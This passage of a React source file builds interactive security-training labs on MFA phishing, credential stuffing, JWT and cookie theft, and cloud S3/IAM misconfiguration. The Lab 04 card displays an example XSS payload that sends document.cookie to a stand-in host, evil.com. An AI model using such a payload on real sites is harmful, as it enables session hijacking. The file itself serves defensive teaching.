            stroke={isPhishingSite && mfaType !== 'webauthn' ? '#f43f5e' : '#10b981'}
            strokeWidth="2"
          />
          <text x="755" y="75" textAnchor="middle" fill="#e2e8f0" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Real SSO Server
          </text>
          <text x="755" y="95" textAnchor="middle" fill="#38bdf8" fontSize="10" fontFamily="monospace">
            sso.auth-lab.local
          </text>
          <text
            x="755"
            y="115"
            textAnchor="middle"
            fill={isPhishingSite && mfaType !== 'webauthn' ? '#f43f5e' : '#10b981'}
            fontSize="10"
            fontWeight="bold"
            fontFamily="monospace"
          >
            {isPhishingSite && mfaType !== 'webauthn' ? 'SESSION STOLEN' : 'PROTECTED'}
          </text>
        </svg>
      </div>

      {/* CONTROLS & OUTCOME */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        <div className="lg:col-span-6 bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="space-y-2">
            <div className="text-xs font-bold uppercase tracking-wider text-slate-300">
              1. Choose Website Link Clicked by User
            </div>
            <div className="grid grid-cols-2 gap-2">
              <button
                onClick={() => {
                  setIsPhishingSite(true);
                  setTested(false);
                }}
                className={`p-3 rounded-xl border text-left transition-all ${
                  isPhishingSite
                    ? 'bg-rose-950/30 border-rose-500 text-rose-200'
                    : 'bg-slate-950 border-slate-800 text-slate-400'
                }`}
              >
                <div className="font-bold text-xs">Fake Phishing Link</div>
                <div className="font-mono text-[11px] opacity-80 mt-0.5">auth-lab-sso.example</div>
              </button>
              <button
                onClick={() => {
                  setIsPhishingSite(false);
                  setTested(false);
                }}
                className={`p-3 rounded-xl border text-left transition-all ${
                  !isPhishingSite
                    ? 'bg-emerald-950/30 border-emerald-500 text-emerald-200'
                    : 'bg-slate-950 border-slate-800 text-slate-400'
                }`}
              >
                <div className="font-bold text-xs">Official Bookmark</div>
                <div className="font-mono text-[11px] opacity-80 mt-0.5">sso.auth-lab.local</div>
              </button>
            </div>
          </div>

          <div className="space-y-2">
            <div className="text-xs font-bold uppercase tracking-wider text-slate-300">
              2. Choose 2nd Factor (MFA) Method
            </div>
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-2">
              {[
                { id: 'sms', label: 'SMS Code', tag: 'Weak' },
                { id: 'totp', label: 'Authenticator App', tag: 'Relayable' },
                { id: 'webauthn', label: 'FIDO2 Passkey', tag: 'Phish-Proof' }
              ].map((m) => (
                <button
                  key={m.id}
                  onClick={() => {
                    setMfaType(m.id as MfaMethod);
                    setTested(false);
                  }}
                  className={`p-3 rounded-xl border text-left transition-all ${
                    mfaType === m.id
                      ? 'bg-cyan-500/15 border-cyan-400 text-white'
                      : 'bg-slate-950 border-slate-800 text-slate-400 hover:border-slate-700'
                  }`}
                >
                  <div className="font-bold text-xs">{m.label}</div>
                  <div className="font-mono text-[10px] text-cyan-300 mt-0.5">{m.tag}</div>
                </button>
              ))}
            </div>
          </div>

          <button
            onClick={runLogin}
            className="w-full py-3 px-4 rounded-xl bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-sm flex items-center justify-center gap-2 transition-colors"
          >
            <Play className="w-4 h-4 fill-current" />
            Test Login Attempt
          </button>
        </div>

        {/* Result Box */}
        <div className="lg:col-span-6 bg-slate-900 border border-slate-800 rounded-2xl p-5 flex flex-col justify-center">
          {!tested ? (
            <div className="text-center space-y-2 py-8">
              <Smartphone className="w-10 h-10 text-slate-600 mx-auto" />
              <div className="text-sm font-medium text-slate-300">
                Click "Test Login Attempt" to see what happens to your session.
              </div>
            </div>
          ) : isBlocked ? (
            <div className="bg-emerald-950/30 border border-emerald-500/40 rounded-xl p-5 space-y-2">
              <div className="flex items-center gap-2 text-emerald-300 font-bold text-base">
                <ShieldCheck className="w-6 h-6 text-emerald-400 shrink-0" />
                <span>
                  {isPhishingSite
                    ? 'Attack Blocked! Passkey Verified Domain Origin'
                    : 'Safe Login on Official Domain'}
                </span>
              </div>
              <p className="text-xs sm:text-sm text-slate-200 leading-relaxed">
                {isPhishingSite
                  ? 'Your FIDO2 Passkey cryptographically signed "auth-lab-sso.example". The real server requires "sso.auth-lab.local" and immediately rejected the fake proxy!'
                  : 'You connected directly to sso.auth-lab.local with no attacker proxy present.'}
              </p>
            </div>
          ) : (
            <div className="bg-rose-950/30 border border-rose-500/40 rounded-xl p-5 space-y-2">
              <div className="flex items-center gap-2 text-rose-300 font-bold text-base">
                <ShieldAlert className="w-6 h-6 text-rose-400 shrink-0" />
                <span>Session Hijacked by Phishing Proxy!</span>
              </div>
              <p className="text-xs sm:text-sm text-slate-200 leading-relaxed">
                Even though you entered a valid {mfaType.toUpperCase()} code, the fake website forwarded it to the real server in real time and stole your logged-in session cookie.
              </p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// LAB 03: LOGIN RATE-LIMITING & CREDENTIAL STUFFING
// ============================================================================

function LabThreeRateLimiting({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [defenseMode, setDefenseMode] = useState<'none' | 'lockout' | 'smart_shield'>('none');
  const [botRunning, setBotRunning] = useState<boolean>(false);
  const [blockedAttacks, setBlockedAttacks] = useState<number>(0);
  const [hackedAccounts, setHackedAccounts] = useState<number>(0);
  const [travelerResult, setTravelerResult] = useState<string>('Not tested yet');

  useEffect(() => {
    if (!botRunning) return;
    const id = setInterval(() => {
      if (defenseMode === 'none') {
        setHackedAccounts((c) => c + 1);
      } else {
        setBlockedAttacks((c) => c + 5);
        onMarkProgress('m3AttackBlocked');
      }
    }, 450);
    return () => clearInterval(id);
  }, [botRunning, defenseMode]);

  const testTraveler = () => {
    if (defenseMode === 'lockout') {
      setTravelerResult('LOCKED OUT! (Botnet triggered hard account lock — Denial of Service)');
    } else if (defenseMode === 'smart_shield') {
      setTravelerResult('ALLOWED! (IP throttled, traveler passed quick MFA check)');
      onMarkProgress('m3TravelerSafe');
    } else {
      setTravelerResult('ALLOWED (No defense active)');
      onMarkProgress('m3TravelerSafe');
    }
  };

  return (
    <div className="space-y-6">
      <LabHeaderCard
        badge="Lab 03 // Botnet Defense & Availability"
        title="Stopping Password-Stuffing Bots Without Locking Out Real Users"
        subtitle="Attackers replay leaked passwords thousands of times per minute. Hard account lockouts let attackers lock out your employees on purpose—use smart IP rate-limiting instead."
        steps={[
          'Start the Botnet Attack with "No Defense" to see accounts hacked',
          'Switch to "Smart Rate-Limit + Step-Up MFA" to block the botnet',
          'Click "Test Traveling Employee" to confirm real users still get in'
        ]}
        objectives={[
          { label: 'Block botnet login flood', done: progress.m3AttackBlocked },
          { label: 'Let traveling employee sign in safely', done: progress.m3TravelerSafe }
        ]}
      />

      {/* INTERACTIVE SVG TRAFFIC DIAGRAM */}
      <div className="bg-slate-900 border border-slate-800 rounded-2xl p-4">
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-2">
          Live Traffic Filtering Diagram
        </div>
        <svg viewBox="0 0 860 185" className="w-full h-auto max-h-48 select-none">
          {/* Top Source: Botnet */}
          <rect x="20" y="18" width="185" height="62" rx="10" fill="#23101c" stroke="#f43f5e" strokeWidth="1.5" />
          <text x="112" y="44" textAnchor="middle" fill="#fda4af" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Botnet Flood
          </text>
          <text x="112" y="64" textAnchor="middle" fill="#f43f5e" fontSize="10" fontFamily="monospace">
            {botRunning ? 'ACTIVE (500 req/min)' : 'Idle'}
          </text>

          {/* Bottom Source: Legitimate Traveler */}
          <rect x="20" y="105" width="185" height="62" rx="10" fill="#0f172a" stroke="#38bdf8" strokeWidth="1.5" />
          <text x="112" y="131" textAnchor="middle" fill="#7dd3fc" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Traveling Employee
          </text>
          <text x="112" y="151" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily="monospace">
            alice (Airport Wi-Fi)
          </text>

          {/* Lines to Shield */}
          <line x1="205" y1="49" x2="345" y2="85" stroke="#f43f5e" strokeWidth="2" />
          <line x1="205" y1="136" x2="345" y2="100" stroke="#38bdf8" strokeWidth="2" />

          {/* Center Shield */}
          <rect
            x="350"
            y="36"
            width="210"
            height="112"
            rx="14"
            fill={defenseMode === 'smart_shield' ? '#06281e' : defenseMode === 'lockout' ? '#271a0c' : '#1e293b'}
            stroke={defenseMode === 'smart_shield' ? '#10b981' : defenseMode === 'lockout' ? '#f59e0b' : '#64748b'}
            strokeWidth="2"
          />
          <text x="455" y="72" textAnchor="middle" fill="#ffffff" fontSize="12" fontWeight="bold" fontFamily="monospace">
            {defenseMode === 'smart_shield'
              ? 'SMART RATE-LIMIT SHIELD'
              : defenseMode === 'lockout'
              ? 'HARD ACCOUNT LOCKOUT'
              : 'NO FIREWALL SHIELD'}
          </text>
          <text x="455" y="96" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily="monospace">
            {defenseMode === 'smart_shield'
              ? '429 Throttle Bots + Step-Up MFA'
              : defenseMode === 'lockout'
              ? 'Locks ALL users after 5 tries'
              : 'All requests pass straight through'}
          </text>

          {/* Line to Server */}
          <line x1="560" y1="92" x2="665" y2="92" stroke="#10b981" strokeWidth="2.5" />

          {/* Right: Login Server */}
          <rect x="670" y="42" width="170" height="100" rx="12" fill="#0f172a" stroke="#10b981" strokeWidth="1.5" />
          <text x="755" y="76" textAnchor="middle" fill="#e2e8f0" fontSize="12" fontWeight="bold" fontFamily="monospace">
            POST /login API
          </text>
          <text x="755" y="98" textAnchor="middle" fill="#10b981" fontSize="10" fontFamily="monospace">
            Blocked: {blockedAttacks}
          </text>
          <text x="755" y="116" textAnchor="middle" fill="#f43f5e" fontSize="10" fontFamily="monospace">
            Hacked: {hackedAccounts}
          </text>
        </svg>
      </div>

      {/* CONTROLS */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        <div className="lg:col-span-6 bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="text-xs font-bold uppercase tracking-wider text-slate-300">
            Select Login Defense Policy
          </div>
          <div className="space-y-2">
            {[
              {
                id: 'none',
                title: '1. No Protection (Open)',
                desc: 'Bots can guess unlimited passwords without delay.'
              },
              {
                id: 'lockout',
                title: '2. Hard Account Lockout (Flawed)',
                desc: 'Locks accounts after 5 fails—lets bots lock out legitimate employees!'
              },
              {
                id: 'smart_shield',
                title: '3. Smart Rate-Limit + Step-Up MFA (Best)',
                desc: 'Slows down attacker IPs (HTTP 429) while letting real travelers verify via MFA.'
              }
            ].map((item) => (
              <button
                key={item.id}
                onClick={() => setDefenseMode(item.id as 'none' | 'lockout' | 'smart_shield')}
                className={`w-full p-3 rounded-xl border text-left transition-all ${
                  defenseMode === item.id
                    ? 'bg-cyan-500/15 border-cyan-400 text-white'
                    : 'bg-slate-950 border-slate-800 text-slate-400 hover:border-slate-700'
                }`}
              >
                <div className="font-bold text-xs sm:text-sm">{item.title}</div>
                <div className="text-xs opacity-80 mt-0.5">{item.desc}</div>
              </button>
            ))}
          </div>
        </div>

        <div className="lg:col-span-6 bg-slate-900 border border-slate-800 rounded-2xl p-5 flex flex-col justify-between space-y-4">
          <div className="space-y-3">
            <div className="text-xs font-bold uppercase tracking-wider text-slate-300">
              Run Traffic Simulations
            </div>
            <div className="flex flex-wrap gap-2">
              <button
                onClick={() => setBotRunning(!botRunning)}
                className={`flex-1 py-2.5 px-4 rounded-xl font-bold text-xs sm:text-sm flex items-center justify-center gap-2 ${
                  botRunning
                    ? 'bg-rose-600 text-white'
                    : 'bg-amber-500 hover:bg-amber-400 text-slate-950'
                }`}
              >
                {botRunning ? <Square className="w-4 h-4 fill-current" /> : <Play className="w-4 h-4 fill-current" />}
                {botRunning ? 'Stop Botnet' : 'Start Botnet Attack'}
              </button>

              <button
                onClick={testTraveler}
                className="flex-1 py-2.5 px-4 rounded-xl bg-cyan-500/20 hover:bg-cyan-500/30 text-cyan-300 border border-cyan-500/40 font-bold text-xs sm:text-sm flex items-center justify-center gap-2"
              >
                <Plane className="w-4 h-4" />
                Test Traveling Employee
              </button>
            </div>
          </div>

          <div className="grid grid-cols-2 gap-3">
            <div className="bg-slate-950 border border-slate-800 rounded-xl p-3">
              <div className="text-[11px] text-emerald-400 font-semibold">Attacks Blocked</div>
              <div className="font-mono text-2xl font-bold text-white">{blockedAttacks}</div>
            </div>
            <div className="bg-slate-950 border border-slate-800 rounded-xl p-3">
              <div className="text-[11px] text-rose-400 font-semibold">Accounts Compromised</div>
              <div className="font-mono text-2xl font-bold text-rose-400">{hackedAccounts}</div>
            </div>
          </div>

          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 text-xs">
            <span className="text-slate-400 font-semibold">Traveler Status: </span>
            <span
              className={`font-mono font-bold ${
                travelerResult.includes('LOCKED')
                  ? 'text-rose-400'
                  : travelerResult.includes('ALLOWED')
                  ? 'text-emerald-400'
                  : 'text-slate-300'
              }`}
            >
              {travelerResult}
            </span>
          </div>
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// LAB 04: JWT & COOKIE PROTECTION
// ============================================================================

function LabFourJwtCookies({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [verifyJwtSignature, setVerifyJwtSignature] = useState<boolean>(false);
  const [jwtStatus, setJwtStatus] = useState<'idle' | 'hacked' | 'blocked'>('idle');

  const [httpOnlyCookie, setHttpOnlyCookie] = useState<boolean>(false);
  const [cookieStatus, setCookieStatus] = useState<'idle' | 'stolen' | 'blocked'>('idle');

  const testForgedAdminToken = () => {
    if (verifyJwtSignature) {
      setJwtStatus('blocked');
      onMarkProgress('m4JwtBlocked');
    } else {
      setJwtStatus('hacked');
    }
  };

  const testXssCookieTheft = () => {
    if (httpOnlyCookie) {
      setCookieStatus('blocked');
      onMarkProgress('m4CookieBlocked');
    } else {
      setCookieStatus('stolen');
    }
  };

  return (
    <div className="space-y-6">
      <LabHeaderCard
        badge="Lab 04 // Tokens & Browser Sessions"
        title="Protecting JWT Tokens & Session Cookies From Tampering and XSS"
        subtitle="After logging in, apps keep you signed in using JWT tokens or cookies. Learn why servers must verify cryptographic signatures and lock cookies with HttpOnly."
        steps={[
          'Turn ON "Verify RS256 Signature" and test a forged Admin JWT',
          'Turn ON "HttpOnly + Secure Cookie" and run the XSS theft probe',
          'Confirm both token forgery and cookie theft are blocked'
        ]}
        objectives={[
          { label: 'Block forged role="admin" JWT', done: progress.m4JwtBlocked },
          { label: 'Block XSS script from reading cookie', done: progress.m4CookieBlocked }
        ]}
      />

      {/* INTERACTIVE SVG JWT & COOKIE DIAGRAM */}
      <div className="bg-slate-900 border border-slate-800 rounded-2xl p-4">
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-2">
          JWT Anatomy &amp; HttpOnly Cookie Vault
        </div>
        <svg viewBox="0 0 860 170" className="w-full h-auto max-h-44 select-none">
          {/* Left: 3-Part JWT */}
          <rect x="20" y="20" width="420" height="130" rx="12" fill="#0f172a" stroke="#38bdf8" strokeWidth="1.5" />
          <text x="230" y="44" textAnchor="middle" fill="#7dd3fc" fontSize="12" fontWeight="bold" fontFamily="monospace">
            JSON Web Token (3 Base64 Parts)
          </text>

          <rect x="35" y="58" width="115" height="45" rx="8" fill="#23101c" stroke="#f43f5e" strokeWidth="1.2" />
          <text x="92" y="78" textAnchor="middle" fill="#fda4af" fontSize="10" fontWeight="bold" fontFamily="monospace">
            1. HEADER
          </text>
          <text x="92" y="93" textAnchor="middle" fill="#fecdd3" fontSize="9" fontFamily="monospace">
            {verifyJwtSignature ? 'alg: RS256' : 'alg: none'}
          </text>

          <rect x="162" y="58" width="135" height="45" rx="8" fill="#1e1633" stroke="#a855f7" strokeWidth="1.2" />
          <text x="229" y="78" textAnchor="middle" fill="#d8b4fe" fontSize="10" fontWeight="bold" fontFamily="monospace">
            2. PAYLOAD
          </text>
          <text x="229" y="93" textAnchor="middle" fill="#e9d5ff" fontSize="9" fontFamily="monospace">
            role: "admin" (forged)
          </text>

          <rect
            x="309"
            y="58"
            width="116"
            height="45"
            rx="8"
            fill={verifyJwtSignature ? '#06281e' : '#1e293b'}
            stroke={verifyJwtSignature ? '#10b981' : '#64748b'}
            strokeWidth="1.2"
          />
          <text x="367" y="78" textAnchor="middle" fill="#6ee7b7" fontSize="10" fontWeight="bold" fontFamily="monospace">
            3. SIGNATURE
          </text>
          <text x="367" y="93" textAnchor="middle" fill="#a7f3d0" fontSize="9" fontFamily="monospace">
            {verifyJwtSignature ? 'Verified ✓' : 'Ignored!'}
          </text>

          <text x="230" y="132" textAnchor="middle" fill="#94a3b8" fontSize="10" fontFamily="monospace">
            {verifyJwtSignature
              ? 'Server checks signature -> Rejects tampered role="admin"'
              : 'Without signature check -> Anyone can edit role to "admin"'}
          </text>

          {/* Right: Cookie Vault vs XSS */}
          <rect
            x="470"
            y="20"
            width="370"
            height="130"
            rx="12"
            fill={httpOnlyCookie ? '#06281e' : '#23101c'}
            stroke={httpOnlyCookie ? '#10b981' : '#f43f5e'}
            strokeWidth="1.5"
          />
          <text x="655" y="46" textAnchor="middle" fill="#ffffff" fontSize="12" fontWeight="bold" fontFamily="monospace">
            Browser Session Cookie Storage
          </text>
          <text x="655" y="75" textAnchor="middle" fill="#cbd5e1" fontSize="11" fontFamily="monospace">
            XSS Script: document.cookie
          </text>
          <text
            x="655"
            y="105"
            textAnchor="middle"
            fill={httpOnlyCookie ? '#34d399' : '#fda4af'}
            fontSize="11"
            fontWeight="bold"
            fontFamily="monospace"
          >
            {httpOnlyCookie
              ? 'LOCKED (HttpOnly) -> Returns "" (Safe!)'
              : 'EXPOSED (localStorage) -> Token Stolen!'}
          </text>
        </svg>
      </div>

      {/* TWO SIMPLE CARDS */}
      <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
        {/* Card A: JWT Tampering */}
        <div className="bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="font-bold text-base text-white flex items-center gap-2">
              <Key className="w-4 h-4 text-cyan-400" />
              Part A: JWT Privilege Escalation
            </h3>
            <button
              onClick={() => {
                setVerifyJwtSignature(!verifyJwtSignature);
                setJwtStatus('idle');
              }}
              className={`px-3 py-1 rounded-lg font-mono text-xs font-bold ${
                verifyJwtSignature
                  ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                  : 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
              }`}
            >
              {verifyJwtSignature ? 'Signature Check: ON' : 'Signature Check: OFF'}
            </button>
          </div>

          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-xs text-slate-300">
            Payload Edited by Attacker:{' '}
            <span className="text-purple-300">{`{ "user": "alice", "role": "admin" }`}</span>
          </div>

          <button
            onClick={testForgedAdminToken}
            className="w-full py-2.5 px-4 rounded-xl bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-xs sm:text-sm"
          >
            Send Forged Admin JWT to Server
          </button>

          {jwtStatus !== 'idle' && (
            <div
              className={`p-3 rounded-xl border text-xs font-medium ${
                jwtStatus === 'blocked'
                  ? 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
                  : 'bg-rose-950/30 border-rose-500/40 text-rose-200'
              }`}
            >
              {jwtStatus === 'blocked'
                ? '401 Unauthorized — Server rejected the forged token because the RS256 signature did not match!'
                : '200 OK — Server trusted role="admin" without verifying the signature!'}
            </div>
          )}
        </div>

        {/* Card B: XSS Cookie Theft */}
        <div className="bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="font-bold text-base text-white flex items-center gap-2">
              <Cookie className="w-4 h-4 text-amber-400" />
              Part B: XSS Session Cookie Theft
            </h3>
            <button
              onClick={() => {
                setHttpOnlyCookie(!httpOnlyCookie);
                setCookieStatus('idle');
              }}
              className={`px-3 py-1 rounded-lg font-mono text-xs font-bold ${
                httpOnlyCookie
                  ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                  : 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
              }`}
            >
              {httpOnlyCookie ? 'HttpOnly Flag: ON' : 'HttpOnly Flag: OFF'}
            </button>
          </div>

          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-xs text-rose-300">
            Malicious Script: <span className="text-slate-300">fetch("evil.com?c=" + document.cookie)</span>
          </div>

          <button
            onClick={testXssCookieTheft}
            className="w-full py-2.5 px-4 rounded-xl bg-amber-500 hover:bg-amber-400 text-slate-950 font-bold text-xs sm:text-sm"
          >
            Run XSS Cookie Theft Probe
          </button>

          {cookieStatus !== 'idle' && (
            <div
              className={`p-3 rounded-xl border text-xs font-medium ${
                cookieStatus === 'blocked'
                  ? 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
                  : 'bg-rose-950/30 border-rose-500/40 text-rose-200'
              }`}
            >
              {cookieStatus === 'blocked'
                ? 'Blocked — HttpOnly prevents JavaScript from reading the session cookie!'
                : 'Stolen — Malicious JavaScript read your token and sent it to evil.com!'}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// LAB 05 (NEW): CLOUD SECURITY (S3 BUCKET & IAM LEAST PRIVILEGE)
// ============================================================================

function LabFiveCloudSecurity({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [bucketPrivate, setBucketPrivate] = useState<boolean>(false);
  const [bucketTestResult, setBucketTestResult] = useState<'idle' | 'leaked' | 'denied'>('idle');

  const [iamLeastPrivilege, setIamLeastPrivilege] = useState<boolean>(false);
  const [iamTestResult, setIamTestResult] = useState<'idle' | 'deleted' | 'blocked'>('idle');

  const testPublicBucket = () => {
    if (bucketPrivate) {
      setBucketTestResult('denied');
      onMarkProgress('m5BucketSecured');
    } else {
      setBucketTestResult('leaked');
    }
  };

  const testIamEscalation = () => {
    if (iamLeastPrivilege) {
      setIamTestResult('blocked');
      onMarkProgress('m5IamHardened');
    } else {
      setIamTestResult('deleted');
    }
  };

  return (
    <div className="space-y-6">
      <LabHeaderCard
        badge="Lab 05 // Cloud Infrastructure & IAM Defense"
        title="Cloud Security: Fixing Public S3 Storage & Over-Permissive IAM Roles"
        subtitle="The #1 cause of cloud data breaches is misconfigured storage buckets and cloud keys with AdministratorAccess (*:*). Lock down both cloud resources below."
        steps={[
          'Set S3 Bucket to "Private + Encrypted" and test anonymous access',
          'Switch Web App IAM Role to "Least Privilege" (read uploads only)',
          'Test a compromised app key trying to delete the production database'
        ]}
        objectives={[
          { label: 'Block anonymous S3 bucket access (403 Denied)', done: progress.m5BucketSecured },
          { label: 'Enforce IAM Least Privilege on Cloud DB', done: progress.m5IamHardened }
        ]}
      />

      {/* INTERACTIVE SVG CLOUD ARCHITECTURE DIAGRAM */}
      <div className="bg-slate-900 border border-slate-800 rounded-2xl p-4">
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-2 flex items-center justify-between">
          <span>AWS / Cloud VPC Security Posture Diagram</span>
          <span className={bucketPrivate && iamLeastPrivilege ? 'text-emerald-400' : 'text-rose-400'}>
            {bucketPrivate && iamLeastPrivilege ? 'CLOUD POSTURE: HARDENED' : 'CLOUD POSTURE: EXPOSED'}
          </span>
        </div>
        <svg viewBox="0 0 860 190" className="w-full h-auto max-h-48 select-none">
          {/* Cloud Boundary Box */}
          <rect
            x="270"
            y="14"
            width="570"
            height="162"
            rx="16"
            fill="#0b1324"
            stroke="#334155"
            strokeDasharray="6,4"
            strokeWidth="1.5"
          />
          <text x="555" y="34" textAnchor="middle" fill="#64748b" fontSize="11" fontWeight="bold" fontFamily="monospace">
            CORPORATE CLOUD ACCOUNT (vpc-prod-01)
          </text>

          {/* Left: Internet / Attacker */}
          <rect x="20" y="50" width="180" height="90" rx="12" fill="#0f172a" stroke="#f59e0b" strokeWidth="1.5" />
          <text x="110" y="82" textAnchor="middle" fill="#fcd34d" fontSize="12" fontWeight="bold" fontFamily="monospace">
            External Scanner
          </text>
          <text x="110" y="102" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily="monospace">
            Anonymous HTTP GET
          </text>
          <text x="110" y="118" textAnchor="middle" fill="#94a3b8" fontSize="10" fontFamily="monospace">
            + Leaked App Key
          </text>

          {/* Arrows into Cloud */}
          <line
            x1="200"
            y1="75"
            x2="305"
            y2="68"
            stroke={bucketPrivate ? '#10b981' : '#f43f5e'}
            strokeWidth="2"
          />
          <line
            x1="200"
            y1="115"
            x2="305"
            y2="132"
            stroke={iamLeastPrivilege ? '#10b981' : '#f43f5e'}
            strokeWidth="2"
          />

          {/* Top Cloud Service: S3 Bucket */}
          <rect
            x="312"
            y="44"
            width="235"
            height="54"
            rx="10"
            fill={bucketPrivate ? '#06281e' : '#23101c'}
            stroke={bucketPrivate ? '#10b981' : '#f43f5e'}
            strokeWidth="1.5"
          />
          <text x="429" y="66" textAnchor="middle" fill="#ffffff" fontSize="11" fontWeight="bold" fontFamily="monospace">
            S3: company-backups-2026
          </text>
          <text
            x="429"
            y="84"
            textAnchor="middle"
            fill={bucketPrivate ? '#34d399' : '#fda4af'}
            fontSize="10"
            fontFamily="monospace"
          >
            {bucketPrivate ? 'PRIVATE + KMS ENCRYPTED' : 'PUBLIC READ (EXPOSED!)'}
          </text>

          {/* Bottom Cloud Service: IAM Role */}
          <rect
            x="312"
            y="110"
            width="235"
            height="54"
            rx="10"
            fill={iamLeastPrivilege ? '#06281e' : '#23101c'}
            stroke={iamLeastPrivilege ? '#10b981' : '#f43f5e'}
            strokeWidth="1.5"
          />
          <text x="429" y="132" textAnchor="middle" fill="#ffffff" fontSize="11" fontWeight="bold" fontFamily="monospace">
            IAM Role: webapp-service
          </text>
          <text
            x="429"
            y="150"
            textAnchor="middle"
            fill={iamLeastPrivilege ? '#34d399' : '#fda4af'}
            fontSize="10"
            fontFamily="monospace"
          >
            {iamLeastPrivilege ? 's3:GetObject (/uploads only)' : 'AdministratorAccess (*:*)'}
          </text>

          {/* Arrow from IAM to Production RDS Database */}
          <line
            x1="547"
            y1="137"
            x2="625"
            y2="137"
            stroke={iamLeastPrivilege ? '#475569' : '#f43f5e'}
            strokeWidth="2"
          />
          <rect
            x="630"
            y="88"
            width="190"
            height="76"
            rx="10"
            fill="#0f172a"
            stroke={iamLeastPrivilege ? '#10b981' : '#f43f5e'}
            strokeWidth="1.5"
          />
          <text x="725" y="116" textAnchor="middle" fill="#e2e8f0" fontSize="11" fontWeight="bold" fontFamily="monospace">
            Cloud SQL / RDS DB
          </text>
          <text x="725" y="134" textAnchor="middle" fill="#38bdf8" fontSize="10" fontFamily="monospace">
            prod-customers-db
          </text>
          <text
            x="725"
            y="150"
            textAnchor="middle"
            fill={iamLeastPrivilege ? '#10b981' : '#f43f5e'}
            fontSize="10"
            fontWeight="bold"
            fontFamily="monospace"
          >
            {iamLeastPrivilege ? 'ISOLATED & SAFE' : 'AT RISK OF DELETION'}
          </text>
        </svg>
      </div>

      {/* TWO CLOUD LAB CARDS */}
      <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
        {/* Scenario A: S3 Bucket */}
        <div className="bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="font-bold text-base text-white flex items-center gap-2">
              {bucketPrivate ? (
                <Cloud className="w-4 h-4 text-emerald-400" />
              ) : (
                <CloudOff className="w-4 h-4 text-rose-400" />
              )}
              1. Cloud Storage Bucket ACL
            </h3>
            <button
              onClick={() => {
                setBucketPrivate(!bucketPrivate);
                setBucketTestResult('idle');
              }}
              className={`px-3 py-1 rounded-lg font-mono text-xs font-bold ${
                bucketPrivate
                  ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                  : 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
              }`}
            >
              {bucketPrivate ? 'Private + Encrypted' : 'Public Read (Unsafe)'}
            </button>
          </div>

          <p className="text-xs text-slate-400">
            Bucket <code className="text-cyan-300">s3://company-backups-2026</code> stores database snapshots and customer CSV exports.
          </p>

          <button
            onClick={testPublicBucket}
            className="w-full py-2.5 px-4 rounded-xl bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-xs sm:text-sm"
          >
            Test Anonymous Cloud Bucket Access
          </button>

          {bucketTestResult !== 'idle' && (
            <div
              className={`p-3 rounded-xl border text-xs space-y-1 ${
                bucketTestResult === 'denied'
                  ? 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
                  : 'bg-rose-950/30 border-rose-500/40 text-rose-200'
              }`}
            >
              <div className="font-bold">
                {bucketTestResult === 'denied'
                  ? 'HTTP 403 AccessDenied — Bucket Secured!'
                  : 'HTTP 200 OK — Data Breach! Files Listed Publicly:'}
              </div>
              {bucketTestResult === 'leaked' && (
                <div className="font-mono text-[11px] text-rose-300">
                  • customers_2026.csv (42 MB) • prod_db_dump.sql
                </div>
              )}
            </div>
          )}
        </div>

        {/* Scenario B: IAM Least Privilege */}
        <div className="bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="font-bold text-base text-white flex items-center gap-2">
              <Key className="w-4 h-4 text-amber-400" />
              2. IAM Service Role Policy
            </h3>
            <button
              onClick={() => {
                setIamLeastPrivilege(!iamLeastPrivilege);
                setIamTestResult('idle');
              }}
              className={`px-3 py-1 rounded-lg font-mono text-xs font-bold ${
                iamLeastPrivilege
                  ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                  : 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
              }`}
            >
              {iamLeastPrivilege ? 'Least Privilege' : 'Admin (*:*)'}
            </button>
          </div>

